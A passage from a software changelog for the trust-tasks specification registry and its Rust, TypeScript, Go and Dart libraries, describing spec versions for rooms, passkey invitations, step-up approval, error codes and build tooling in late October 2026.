* feat(peer-check): peer-check/ask 0.1 — a signed yes or no from a peer's own device

  One party asks another a short question, such as "did you just ask me
  for this?", over a channel they already share. The responder's device
  prompts its user and returns a signed answer that echoes the challenge
  and carries the task digest of the request, so the asker can verify it
  against the responder's DID and it cannot be replayed against another
  ask.

  Draft. Specification, schema, negative examples and the regenerated Rust,
  TypeScript, Go and Dart bindings.

- **rooms/keys/act**: 0.9 completes rooms/records/put/0.4 ([#990](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/990))

rooms/records/put/0.4 ([#987](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/987)) lets a record on an open room carry a file,
  its description and random file key in cleartext.file. 0.8's table is
  closed (Recipient item 1) and names records/put at 0.1–0.3 only, so a
  conforming key holder refuses 0.4 with typeNotActable: a member whose keys
  their key holder holds could upload an open room's blob (upload/begin/0.2
  is in the table) but never write the record that names it, and the blob
  would sit unreferenced until collected.

  0.9 adds rooms/records/put/0.4 to the put row, write, presentation
  inserted, completed exactly as 0.3. The key holder neither mints nor checks
  the file key: the producer mints it (put 0.4 Producer item 7), the host
  checks the record (Host item 12), and the key holder signs what it was
  handed unaltered (Recipient item 6).

  Schemas are 0.8's and no error code is added; the table only widens, so
  0.9 declares extends: "0.8" and every spec naming 0.8 stays current. All
  four bindings regenerated.



## [0.36.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.2...trust-tasks-rs-v0.36.3) — 2026-10-30


### Added

- **rooms/records/put**: 0.4 lets an open room's record carry a file ([#987](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/987))

An open room could hold notes and nothing else. A file's description
  (FileManifest) could only travel inside a sealed record body, and its key could
  only be derived from the room's per-epoch storage key, and an open room has
  neither: no sealed body, and no group to derive a key from. rooms/blobs/* never
  cared about the tier; the gap was entirely on the record side.

  - rooms/records/put/0.4 (extends 0.3): cleartext gains an optional `file`, a
    FileManifest, and `blobs` may name that file's blob. On an open room the
    host, which can read the record, refuses with malformedRequest a record whose
    `blobs` is not exactly `cleartext.file.blobRef`, names a blob without a
    `file`, or whose `file` carries no `fileKey`.
  - rooms/_shared/0.1 FileManifest gains an optional `fileKey` (additive): on an
    open room the uploader mints the file key at random for that one file and
    carries it there; it MUST be absent from a sealed body, where the key is
    derived. Padding, STREAM, associated data and reading are unchanged, so
    there is one blob format and one reader for every tier. The key in the clear
    withholds nothing from the host, which the open tier never did, but keeps
    the stored blob opaque to a party holding only the storage.
  - The descriptions of `name` and `digest` now say what holds on each tier.

  All four bindings regenerated.

- **vtc/admin/invites**: Create and list 0.2 — passkey invitations, with did optional ([#989](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/989))

* feat(vtc/admin/invites): create and list 0.2 — passkey invitations, with did optional

  vtc/admin/invites/create 0.1 required `did`, so an administrator could invite
  only someone who already held a DID in a wallet; a passkey invitation — whose
  administrator DID is derived from the passkey registered at
  vtc/install/claim/passkey/finish 0.1 — could be issued only by the operator on
  the host.

  create 0.2:
  - `did` is optional. Present: a wallet invitation (claimed with
    vtc/install/claim/{start,finish} 0.3). Absent: a passkey invitation.
  - `did`, when present, must begin `did:`.
  - Both kinds confer the same authority: an administrator entry with the
    community's full administrative authority, delegated by the inviter,
    labelled with `label`. A wallet invitation writes it now for a DID with no
    entry; a passkey invitation records it with the invitation and
    passkey/finish item 9 writes it for the derived DID.
  - A passkey invitation costs what an entry-writing wallet invitation costs
    (the inviter's step-up, another administrator's consent): at its claim no
    administrator is present to authorise it, so issuing it is the grant.
  - The response gains a required `kind` (`wallet` | `passkey`);
    `aclEntryCreated` is always false for a passkey invitation.

  list 0.2 (with vtc/_shared/0.2/invite): each InviteSummary gains a required
  `kind`; a passkey invitation's `targetDid` is absent until it is consumed, then
  the derived DID.

  revoke is unchanged (it takes only `jti`); its prose now links the 0.2
  versions.

- **vta/dids**: Method-neutral key-role family, creation and recovery, with per-method profiles ([#986](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/986))

* feat(vta/dids): method-neutral key-role family, creation and recovery, with per-method profiles



## [0.36.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.1...trust-tasks-rs-v0.36.2) — 2026-10-29


### Added

- **auth/step-up/approve-response**: 0.7 — the approver's own passkey assertion is evidence on its own ([#983](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/983))

0.5 and 0.6 required the approver's framework proof on every answer, and 0.6
  counted a console key's proof as the administrator's it acts for, while
  auth/signing-key/enroll/0.2 item 7 forbids a delegated key's proof on any
  approve-response. A console administrator therefore had no conforming answer:
  the console holds only a delegated key.

  0.7 resolves the contradiction in enroll's favour:
  - a delegated key's proof never counts as the approver's, for any gate
    (subjectMismatch);
  - approval evidence is the approver's own: a proof by its own DID
    (didSigned, approverSigned, every denial), or a user-verified WebAuthn
    assertion by a passkey the relying party registered to the approver, over
    the step-up challenge it bound to this approval — with no proof required;
  - an answer with no proof decides only what the assertion and the relying
    party's own state determine (decision approved, subject, session, bound
    operation, acr from the assertion; grantedAcr and ext ignored), and the
    pending step-up is taken atomically, since an unproved document's id is the
    sender's to choose;
  - proofRequirement is RECOMMENDED, conditional per gate;
  - assertionInvalid reasons are lowerCamelCase, adding userNotVerified and
    credentialNotAccepted.

  auth/signing-key/enroll/0.2's reference design (step 2) now answers with 0.7,
  unsigned, naming identityDid as issuer. Prose references to 0.6 elsewhere move
  to 0.7 (npm run fix-stale-references); approve-request/0.5 no longer says the
  answer is always signed.

- **vtc/members/role/set**: A community role moves with its own task ([#982](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/982))

vtc/members/role/set/0.1 moves a subject's community role — member,
  moderator, issuer, admin, or a custom role — with a compare-and-swap on
  fromRole. Until now the community role moved with acl/change-role/0.1, which
  0.2 superseded with a purely administrative-role move; the community role,
  its role credential and the community's role-change policy are the VTC's
  notions, not the access-control list's, so they get a VTC task and
  acl/change-role stays the generic operation.

  What the move carries:
  - the administrative authority the community role implies, when the entry's
    authority is exactly the one its current role implies; authority stated on
    its own (acl/grant or acl/update 0.2) is kept and only the role moves;
  - a role credential (role VAC) re-issued at the new role for a subject with a
    member record, returned as roleVac and delivered best-effort.

- **rs**: A guarded consumer for Trust Tasks of any type ([#969](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/969)) ([#980](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/980))

A consumer that opens a document of any type, routes on `type` and answers
  an unknown one `unsupportedType` could not be written: the bindings'
  pack/unpack required `P: Payload`, which `serde_json::Value` and
  `ErrorPayload` are not, and `TspConsumer` (like the DIDComm consumers) had
  no path that kept the duplicate-execution record for such a consumer.

  - The bindings' `pack_trust_task` / `unpack_trust_task` (TSP, DIDComm v2.1,
    DIDComm v1 `build_message`) take any `Serialize` / `DeserializeOwned`
    payload. None of them read a `Payload` constant; the bound only refused
    `TrustTask<Value>` and `ErrorResponse`. Loosening a bound is not a break.
  - `ErrorPayload` implements `Payload`. `TYPE_URI` is the version the library
    emits, now the one constant `TRUST_TASK_ERROR_TYPE_URI` (0.6) that
    `trust_task_error_type_uri()` parses; check-bindings reads it there. The
    policy constants are the 0.6 front matter's (recipient REQUIRED, proof
    RECOMMENDED).
  - `consume_dispatched` runs `consume_inbound`'s pipeline for a
    `TrustTask<Value>` routed by an `AsyncDispatcher`. The spec policy and
    payload schema come from the registration the document routes to (now
    recorded by `on_async`). `unsupportedType`, `unsupportedVersion` and a
    payload the handler's `P` cannot hold are refused before the item-11 record
    is written, so they never burn an `id`. The rest is the same code:
    `consume_inbound` and `consume_dispatched` both call one private
    `consume_core`, so freshness, the §4.8.1 cross-check, proof verification
    over the document as received, the per-spec checks and the record cannot
    diverge. Forward routes along a declared extension are pruned exactly as
    `AsyncDispatcher::dispatch` prunes them, which now shares the routing step.
  - `TspConsumer`, `DidcommConsumer` and `DidcommV1Consumer` gain
    `receive_dispatched` / `consume_dispatched` (and `receive_from_dispatched`
    for DIDComm v2.1), keeping each consumer's record and freshness policy.

  The HTTPS server already routes on `type` with its own record, so it needs
  nothing. TypeScript, Go and Dart have no dispatcher: their consume functions
  take the spec as a value and their unpack is untyped, so the caller routes
  then consumes; CLAUDE.md records the difference.

- **vtc/install/claim/passkey**: Passkey install ceremony under its own slug ([#976](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/976))

* feat(vtc/install/claim/passkey): passkey install ceremony under its own slug

  vtc/install/claim/{start,finish} 0.3 is a different ceremony from 0.2: the
  founder claims under a DID they already control, with a step-up approver.
  Because 0.3 is a later version of the same slug, it superseded 0.2, and the
  passkey install was scheduled for withdrawal with it, although 0.3 itself
  says "a passkey install keeps using 0.2".

  The two cannot share a 0.4: finish 0.3 declares `proof` REQUIRED (the
  founder's signature as their DID is the proof of control, enforced from the
  front matter by every consumer), and the passkey ceremony cannot carry one
  (the installer holds no key until the passkey exists). One version serving
  both would leave the wallet ceremony's proof requirement to prose.

  So the passkey ceremony moves, wire-unchanged, to
  vtc/install/claim/passkey/{start,finish}/0.1, and each ceremony versions on
  its own:

  - Payloads are 0.2's; framework Ext re-pinned to 0.4; Security & Privacy,
    Authorization, Request/Response examples written to current conventions.
  - passkey/finish declares the response `proof` REQUIRED and
    `discloses: secret`: it carries the bearer setup-session token (as
    finish 0.3's does). 0.2 declared neither.
  - vtc/install/claim/{start,finish} 0.2 are retired with `supersededBy`
    naming the passkey slug, so their deprecation note points at the right
    successor rather than at the wallet ceremony.
  - start 0.3's `tokenNamesNoDid` and the 0.3 change notes point at the new
    slug instead of 0.2.

  Also fixes persona/contact/put 1.2's Status paragraph, which still carried
  1.1's "Version 1.0 remains in force; 1.1 is a backwards-compatible MINOR
  increment".

- **rooms/owner/group/remove**: 0.4 — remove a private room's member from the group ([#975](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/975))

0.2 and 0.3 refused a `private` room with `privateRoom` and sent the owner
  to 0.1, which the spec called the way to remove a member of a private room.
  0.1 is superseded all the same, so once it is withdrawn no task could take
  a private-room member out of the MLS group.

  0.4 takes that tier in. On an `attributed` room it is 0.3: withdraw the
  member's credentials at the host first, then advance. On a `private` room
  it removes the leaf and advances the room, builds no revocation list (the
  host cannot be told whom to refuse), and answers `withdrawn: false`.

  - `privateRoom` is no longer declared.
  - `signingKeyId` is optional; still required (as `noSigningKey`) on any
    room that is not private.
  - The response gains a required `withdrawn` boolean; `revocation` is
    present only when it is true.
  - Item 8 (settling a pending removal) is 0.3's, with a pending removal that
    carries no list settled by its step 3 alone.
  - A producer MUST NOT report `withdrawn: false` as a withdrawal.

  Prose links to remove/0.3 in neighbouring rooms specs move to 0.4
  (fix-stale-references). vtc/rooms/community/members/remove 0.2 and
  rooms/owner/revoke 0.1 are clarified in place to allow 0.4 for a private
  room alongside 0.1.

- **build**: An opt-in Type URI index for generated tasks ([#974](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/974))


### Fixed

- Stamp issuedAt in whole seconds in every library ([#970](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/970)) ([#979](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/979))

Rust wrote `issuedAt` with `Utc::now()`, which chrono serializes at the
  clock's precision: nine fractional digits on Linux, on every error response
  `dispatch_or_reject` / `reject_with` built and every response `respond_with`
  built. TypeScript wrote milliseconds with `toISOString()`. SPEC §13.1 item 3
  calls a full-precision timestamp a fingerprint and lets a producer round
  `issuedAt` down; readers with a narrower RFC 3339 profile refused these
  documents.

  Every instant the framework stamps is now UTC in whole seconds, rounded
  down, the form Go (`SystemClock`) and Dart (`systemClock`) already wrote:

  - trust-tasks-rs: new `issued_at_now()`, used by `reject_with_recipient`,
    `respond_with` and the dispatchers' error responses.
  - trust-tasks-https: the client's default `issuedAt` and the server's two
    fallback error documents.
  - trust-tasks-capability-client: built documents and `new_attempt`.
  - @openvtc/trust-tasks: new `issuedAtNow()`, the default clock of
    `rejectWithRecipient` / `rejectWith` / `respondWith`.
  - @openvtc/trust-tasks-capability-client: built documents and `newAttempt`.

  A whole second is inside every acceptance window a consumer applies, so no
  specification has to opt in; the minute or hour §13.1 permits is left to a
  specification that states its skew. Rounding down never future-dates a
  document (§7.2 item 13). Readers are unchanged and keep accepting any RFC
  3339 precision and offset; received documents are never re-stamped, so
  proofs and item-11 digests are unaffected.

  The same vectors are pinned in all four libraries (tests/issued_at_precision.rs,
  test/issued-at.test.ts, trusttasks/issued_at_test.go,
  test/issued_at_test.dart): what is written, and that 0, 1, 3, 6 and 9
  fractional digits and an offset are all read.



### Specifications

- **vtc/install/claim/passkey**: Prove possession of the passkey before any authority ([#978](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/978))

A WebAuthn registration under the `none` attestation format, which most
  platform passkeys use, signs nothing: it names the key the administrator's
  DID is derived from but does not prove the installer holds it. The passkey
  install now proves possession before a setup-session token is minted or any
  administrator entry is written, whatever the attestation format.

  - start's response adds `assertionOptions` (required): request options with
    a second fresh challenge (>=128 bits, distinct from the creation
    challenge, single-use, bound to the registration), no allowCredentials.
  - finish's request adds `webauthnAssertion` (required): one
    navigator.credentials.get() assertion by the just-registered credential
    over that challenge. finish verifies it as WebAuthn §7.2 does, against
    the registered key (EdDSA/Ed25519 or ES256/P-256), before consuming the
    token, minting the setup-session token or writing an entry. Refusal:
    new declared code `possessionUnproven`, nothing consumed.
  - For an invitation of an additional administrator (the community already
    has one, so vtc/admin/bootstrap answers alreadyBootstrapped), finish
    writes the entry for the derived DID, after the assertion. On a fresh
    community bootstrap writes it from the setup-session token, as before.
  - Security & Privacy: possession is proven before any authority is granted.

  Tightened in place: both versions are `draft` and unreleased (merged in
  #976, held in Release PR #977), so SPEC §5.2's draft allowance applies and
  check-published-schemas has no released copy to compare against.
  vtc/admin/bootstrap/0.1 is unchanged and keeps working for its other caller,
  vtc/install/claim/finish 0.3: the assertion rides in finish, not bootstrap,
  because bootstrap never runs for an invited administrator.

  VTI note: `vtc admin invite` will have two kinds — `--did X` uses the 0.3
  wallet ceremony (token names X); no `--did` is a passkey invite, whose ACL
  entry is written from the derived DID at finish (or at bootstrap on a fresh
  community).



## [0.36.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.0...trust-tasks-rs-v0.36.1) — 2026-10-28


### Added

- **vta/contexts/delete**: 1.1 — settle host copies first; abandonHostCopies ([#967](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/967))

1.0 removed every local record and reported a host copy it could not
  remove in daemonCleanupErrors after the fact, so the caller learned that
  DIDs were still resolving only once the records — and the keys that
  could remove them — were gone. A DID whose hosting server was no longer
  registered refused the whole deletion, with no way to complete it through
  this task: a context whose host had gone for good could not be deleted.

  1.1 settles every host copy before anything local is removed. A copy
  that cannot be confirmed removed (host down, refusing, unanswered, or no
  longer known to the VTA) refuses with the new
  vta/contexts/delete:hostCleanupFailed — retryable, details pinned by a
  detailsSchema listing each DID, its server and why — and nothing local
  is deleted. A producer shows those DIDs to a human and asks whether to
  wait for the host or retry with the new abandonHostCopies, which
  completes the deletion and reports the abandoned copies in
  daemonCleanupErrors. A host answering that it no longer holds the log has
  removed it, so a retry after a partial settle completes. The consumer
  SHOULD bound the time spent on hosts, in total, to answer within the
  requester's timeout.

  abandonHostCopies is an explicitness flag like force, not a privilege,
  and a producer MUST NOT set it on a first attempt without being told to.
  A 1.1 consumer still accepts 1.0 and answers it as 1.0 specifies.

  Regenerated the Rust, TypeScript, Go and Dart bindings; 1.0 is now
  marked superseded. The stale-reference fixer moved create/1.0 and
  preview-delete/1.0's links to 1.1.



## [0.36.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.35.4...trust-tasks-rs-v0.36.0) — 2026-10-27


### Added

- **ts, go**: Trust-task-error/0.6 and the unsupportedExtension and indeterminate standard codes ([#961](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/961))

* feat(ts)!: trust-task-error/0.6 and the unsupportedExtension and indeterminate standard codes

  Framework 0.7.0 added unsupportedExtension to the standard codes, and the
  indeterminate ruling (SPEC §8.3) adds indeterminate: the recipient could
  not decide because something it needed and does not control could not
  be obtained or checked, which is neither a refusal nor a failed
  verification. Both live in the closed code list of the trust-task-error
  payload schema, so they need a new version.

  - specs/trust-task-error/0.6: both codes appended to the enum, and
    extends: "0.5", which the build checks. References to 0.5 across the
    registry therefore stay current, and no other spec changes.
  - All four libraries recognize both codes and emit 0.6:
    trust_task_error_type_uri(), TRUST_TASK_ERROR_TYPE_URI,
    TrustTaskErrorTypeURI and trustTaskErrorTypeUri move together.
    Rust's StandardCode is hand-written (trust-task-error is in
    SKIP_SLUGS) and gains UnsupportedExtension and Indeterminate, with
    indeterminate retryable by default as §8.3 gives it.
  - The HTTPS binding's status table maps unsupportedExtension to 422 and
    indeterminate to 503, in the binding prose, trust-tasks-https and
    trust_tasks_https. The Dart package spells the new codes out so it
    still builds against a core that predates them.

  Breaking for @openvtc/trust-tasks only: StandardCode is a closed union
  there, so an exhaustive switch over it stops compiling. Rust's
  StandardCode is #[non_exhaustive] and Go's and Dart's are open string
  types, so the change is additive for them.

  Part of trustoverip/dtgwg-trust-tasks-spec#42.



### Specifications

- **policy**: A consent decision carries its quorum and self-approval rule ([#960](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/960))

policy/_shared/0.3 gave requireConsent.minApprovals a default of 1 and
  requireConsent.excludeRequester a default of false. JSON Schema defaults
  are annotations, but generators apply them, so a decision that omitted
  either sent a quorum of one, or let the requester approve itself, with
  nothing on the wire to show that nobody had chosen it. SPEC §6.6 rule 5
  now forbids a governance default in a shared schema component.

  - policy/_shared/0.4: both members required, defaults removed.
    task-consent/request/0.1 already requires both, so the policy decision
    and the consent request now agree.
  - policy/evaluate/0.4: policy/evaluate/0.3 re-pinned to the new
    component, which is its only change; the Security & Privacy section
    gains the four sub-headings a new version must carry.
  - policy/get/0.1 and policy/active/0.1 stay on 0.3: they use only
    PolicyModule, which is unchanged.
  - Stale references in task-consent prose moved to policy/evaluate/0.4.
  - Rust, TypeScript, Go and Dart regenerated. 0.1 to 0.3 of
    policy/evaluate are now marked superseded by 0.4.

  Part of trustoverip/dtgwg-trust-tasks-spec#39.



## [0.35.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.35.3...trust-tasks-rs-v0.35.4) — 2026-10-27


### Added

- The prebuilt specification modules are deprecated in all four libraries; generate the tasks you use ([#954](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/954))

Milestone 5 of docs/design/consumer-side-generation.md. Every prebuilt module
  outside the framework's own specifications (trust-task-*, trust-ceremony-*,
  _framework/) is deprecated, so that an application is told to pin the tasks it
  uses with the trust-tasks CLI and generate them instead. Nothing is removed:
  the withdrawal batch that removes them is chosen later, at least 90 days after
  this ships.

  Each library marks the prebuilt entry point where its toolchain reports a
  deprecation, never the module body, which is also what the consumer-side
  generators emit:

  - Rust: #[deprecated] on each gated family module in trust-tasks-rs's
    specs/mod.rs (trust-tasks-codegen). It reaches every path and item under the
    module; framework modules and trust-tasks-build's output are unmarked.
  - TypeScript: the root index re-exports each module as
    `import * as _X …; /** @deprecated … */ export import X = _X;`, because
    TypeScript ignores @deprecated on `export * as`. API compatibility against
    0.27.8: nothing removed or changed. A deep import of a module file is not
    marked; TypeScript has no module-level deprecation.
  - Go: a `Deprecated:` paragraph in each prebuilt package's doc, which gopls and
    staticcheck (SA1019) report on import.
  - Dart: @Deprecated on each prebuilt library's `library` directive, which the
    analyzer reports on import from another package. This package's own tests
    use them, so analysis_options ignores the same-package diagnostic SDKs
    before 3.4 report.

  The TS, Go and Dart equivalence tests mask exactly the mark; every consumer
  generator is still held to the prebuilt tree as before. Hand-written Rust that
  uses prebuilt modules on purpose — the acl-specimen test modules, the
  integration tests and the examples — carries #[allow(deprecated)]; none of the
  runtime does.

  GETTING-STARTED, the four library READMEs, the design doc and CLAUDE.md say
  so, and point at each language's generator.



### Documentation

- An extended error code is read against the Type URI it answers, in SPEC.md and all four libraries ([#953](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/953))

SPEC.md is regenerated from canonical main (trustoverip/dtgwg-trust-tasks-spec
  #35): an extended code carries a slug but no authority, so a party resolves
  it against the Type URI of the document the error reports on
  (inResponseTo.typeUri, else the request correlated by threadId) and never by
  its string alone; the namespace is always the slug's /-form, and the local
  code contains no colon. The regeneration also brings in #33 (declared
  `extends`, and `withdrawn` after a version is superseded), which the site
  already serves.

  Each library's extended-code docs say the same where a reader meets it:
  Rust's TrustTaskCode::Extended, TypeScript's extendedCode, Go's ExtendedCode
  and Dart's extendedCode.



## [0.35.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.35.2...trust-tasks-rs-v0.35.3) — 2026-10-26


### Documentation

- How a Rust application generates only the tasks it uses ([#936](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/936))

GETTING-STARTED.md gains the client-side path: trust-tasks-cli to pin, trust-tasks-rs without default features plus trust-tasks-build in build.rs, and the facade variant (`runtime_path("::trust_tasks")`). trust-tasks-rs's README points at it from its feature section. Both verified as an outside client would use them: the crates.io CLI pinning from trusttasks.org, then a build against crates.io trust-tasks-build 0.1.0 and trust-tasks-rs / trust-tasks 0.35.1.



## [0.35.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.35.1...trust-tasks-rs-v0.35.2) — 2026-10-26


### Added

- **cli, build, rs**: Pin and generate tasks from third-party sources beside the registry's ([#934](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/934))

* feat(cli, build, rs): pin and generate tasks from third-party sources beside the registry's

  SPEC §6.1/§6.5 already allow specifications under another authority, with
  a slug unique only within its authority. An application can now pin them
  from a third-party registry and generate them with the official ones.

  trust-tasks-cli
  - trust-tasks.toml gains [sources.<name>] (url = "https://…" or
    path = "<dir>"); tasks are named "<source>:<slug>", and on the command
    line `trust-tasks add acme:payments/settle/1.0`. add, update, check,
    fetch, list and remove all take sourced tasks; a source serves the
    trusttasks.org layout (index.json, bundle.json, by-digest).
  - The lock (still version 1) records [sources.*] and `source =`, sorted
    official first, then source, slug, version; bundles vendor to
    trust-tasks/@<source>/…. Every lock read or written is also held to
    trust-tasks-build's reading of it.
  - Refused: a sourced bundle under https://trusttasks.org/ (SPEC §6.5
    item 1) and an official one outside it; a framework slug from a source;
    two pins with one Type URI; a source named like a pinned official
    family; a malformed source name or an http url; a bundle whose Type
    URI, slug and version disagree with each other or the lock.
  - `trust-tasks registry build --specs --type-uri-prefix --out
    [--official-specs]` builds a third party's specs/ tree into the served
    layout, by-digest store included. TRUST_TASKS_CA_FILE trusts an
    internal CA.

  trust-tasks-build
  - Lock parsing accepts [sources.*] and `source`; a sourced task is
    generated under a top-level module named for its source
    (tasks::acme::payments::settle::v1_0) and read from its vendored path.
    Identity is the bundle's Type URI in any SPEC §6.1 form; EXTENDS and
    declare_extends() key by it.
  - New `publish` feature: the bundle builder (front matter, policy, $ref
    inlining incl. absolute https://trusttasks.org component refs,
    lifecycles, canonical JSON, the served layout), moved out of
    trust-tasks-codegen so the registry and third parties share one
    builder. The codegen's official bundles and trust-tasks-rs modules are
    byte-identical.

  trust-tasks-rs
  - TypeUri parses every SPEC §6.1 form — https and other path forms, DID
    URLs, and urn:<nid>:<prefix>:spec:<seg>:…:<M.N> — and prints each back
    exactly; http stays refused (its error text claimed otherwise).
  - The dispatchers and read_as decide unsupportedVersion vs
    unsupportedType by authority and slug, so another authority's acl/show
    is an unsupported type, not an unsupported version of the registry's.

  examples/consumer-app pins acme:vault/get/0.3 — the registry's slug and
  version under https://tasks.example.com — from a fixture registry, and
  dispatches both.



## [0.35.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.35.0...trust-tasks-rs-v0.35.1) — 2026-10-26


### Added

- **rs, build, cli**: An application generates only the tasks it pins, and builds three of them in 8 s instead of 140 s ([#930](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/930))

* feat(rs, build, cli): an application generates only the tasks it pins, and builds three of them in 8 s instead of 140 s

  Milestone 2 of consumer-side generation (docs/design/consumer-side-generation.md).

  - trust-tasks-cli: the `trust-tasks` command — add, remove, update, fetch,
    check, list. trust-tasks.toml is the intent, trust-tasks.lock the
    resolution; bundles are vendored by digest from the append-only
    /specs/by-digest/ store, which deploy now writes and never deletes.
  - trust-tasks-build: an application's build.rs generates the versions its
    lock pins, after verifying each vendored bundle against the lock. The
    per-module generator moved here from trust-tasks-codegen, which now goes
    spec → bundle → generate_module and regenerates the repo byte-identically.
  - trust-tasks-rs (additive): a hidden `__private` re-export of serde,
    serde_json, regress and chrono, `extension::declare_extends` so the
    dispatchers route along app-generated `extends` chains, and a hidden
    `DeclaredErrorCode::__from_declaration`.
  - Bundles carry `propertyOrder`, the authored member order the canonical
    form sorts away.
  - examples/consumer-app pins three tasks: cold build 8.1 s / 0.41 GB, against
    140.2 s / 17.4 GB for trust-tasks-rs with every prebuilt module.

  Both new crates are `release = false` until their manual first publish.

- **specs**: Registry/* in lowerCamelCase, with a validity window on trust records ([#925](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/925))

* feat(specs): registry/* in lowerCamelCase, with a validity window on trust records

  New versions of every live registry/* spec move the family from TRQP's
  snake_case to the registry-wide lowerCamelCase convention, and give trust
  records an optional validity window so a query's `context.time` has
  something to be judged against (TRQP v2.0, Identifiers: `time` is "the
  datetime as of which the target authority statement is valid").

  - registry/_shared 0.2: TrustRecord members entityId, authorityId,
    recordType; new optional validFrom (inclusive) / validUntil (exclusive).
  - registry/authorization 0.2, registry/recognition 0.2: entityId,
    authorityId; time_evaluated -> evaluatedAt and time_requested -> asOf,
    per the `<event>At` / `asOf` instant conventions. New Evaluation section:
    outside the window the answer is false; a registry evaluating at its own
    clock MAY start a record up to 60 s before validFrom, never extends
    validUntil, and evaluates an explicit context.time exactly. A TRQP field
    names table gives the mapping a registry applies on the plain HTTP
    TRQP binding.
  - registry/record/put 0.3, registry/record/query 0.3,
    registry/record/delete 0.2: renamed members; put defines the window and
    rejects validFrom >= validUntil as malformedRequest.
  - registry/did/rotate 0.2: preRotationCount, newScid, newVersionId.

  The superseded versions stay published. Stale prose links in git-trust and
  vtc/directory/card/publish are moved to the new versions, and the TRQP
  instant-name allowlist entries are dropped, since no current spec uses them.
  Libraries regenerated.

- **rs, https, dart-https**: Answer trust-task-discovery 0.3, and move every hand-written use off the versions the first withdrawal batch removes ([#924](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/924))

* ci: warn about hand-written imports of versions due in the next withdrawal batch, and fail inside 30 days of it



### Fixed

- **rs**: Keep the published crate well under crates.io's 10 MB upload limit ([#926](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/926))

* fix(rs): keep the published crate well under crates.io's 10 MB upload limit

  `cargo package -p trust-tasks-rs` produced a 9.96 MB .crate: the next release
  adding a few spec versions would have failed to publish. Three changes, none
  visible in the API, take it to 7.80 MB:

  - Exclude the generated conformance tests (tests/conformance, 1,057 files)
    from the package. They run in this repository's CI; a consumer never
    compiles another crate's integration tests.
  - Drop the `<details><summary>JSON schema</summary>` block typify writes into
    every generated type's doc comment. It restated the type's schema, nested
    types included, once per enclosing type — 11–14 MB of source. The prose
    description is kept; the schema itself is PAYLOAD_SCHEMA and the published
    document at the Type URI.
  - Emit PAYLOAD_SCHEMA compact rather than pretty-printed. The value is the same
    JSON (check-bindings parses it and agrees across all four languages); only
    the whitespace a validator never reads is gone.

  Generated source: 87 MB → 71 MB. clippy --all-features -D warnings, the acl
  tests and rustdoc -D warnings pass.



## [0.35.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.34.2...trust-tasks-rs-v0.35.0) — 2026-10-26


### Added

- **specs**: A version may declare it extends an earlier one, and every library reads the newer version as the older ([#922](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/922))

* feat(specs): an extends declaration the build checks, and that keeps references along its chain current

- **codegen**: Superseded and retired spec versions are deprecated in every library, and withdrawn ones leave them in a quarterly batch ([#921](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/921))

* feat(go): mark superseded and retired spec versions deprecated, and omit withdrawn ones

  Every generated request package now exports `const Deprecation` (empty for a
  current version, otherwise "superseded by <slug>/<M.N>", "retired; use
  <slug>/<M.N>" or "retired"), and a deprecated version's Payload and Response
  types carry a `// Deprecated:` paragraph. A version with `status: withdrawn`
  gets no package at all. The rule is derived independently from front matter,
  per SPEC "Superseded and Withdrawn Versions".

- **vault**: Vault/credentials/get 0.2 returns an SD-JWT or an mdoc, not only a JSON object ([#919](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/919))

get/0.1 answered with `credential`, a JSON object, so a maintainer holding an
  SD-JWT (a compact string) or an mdoc (CBOR) had no conforming answer: it could
  neither return the body nor turn it into an object without destroying the
  proof the body carries.

  0.2 returns the body the way receive/0.1 accepts it: `credential` for a JSON
  object, `credentialBase64` for anything else, exactly one of the two, plus a
  required `format` (an OpenID4VC format identifier: ldp_vc, dc+sd-jwt,
  mso_mdoc, jwt_vc_json) so a consumer never sniffs the body. The request is
  unchanged. 0.1 is retired, superseded by 0.2; references to it now name 0.2.

- **build**: Fail the build on a reference to a superseded spec version, and bring every current spec up to date ([#918](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/918))

A new check, scripts/lib/stale-references.mjs, run by the registry build:
  no latest, non-retired spec may name another spec at a version that spec
  has since superseded — in a schema, a description, a prose link or
  mention, or an example. `npm run fix-stale-references` rewrites the text
  references (links, mentions, descriptions; a lone version in a moved
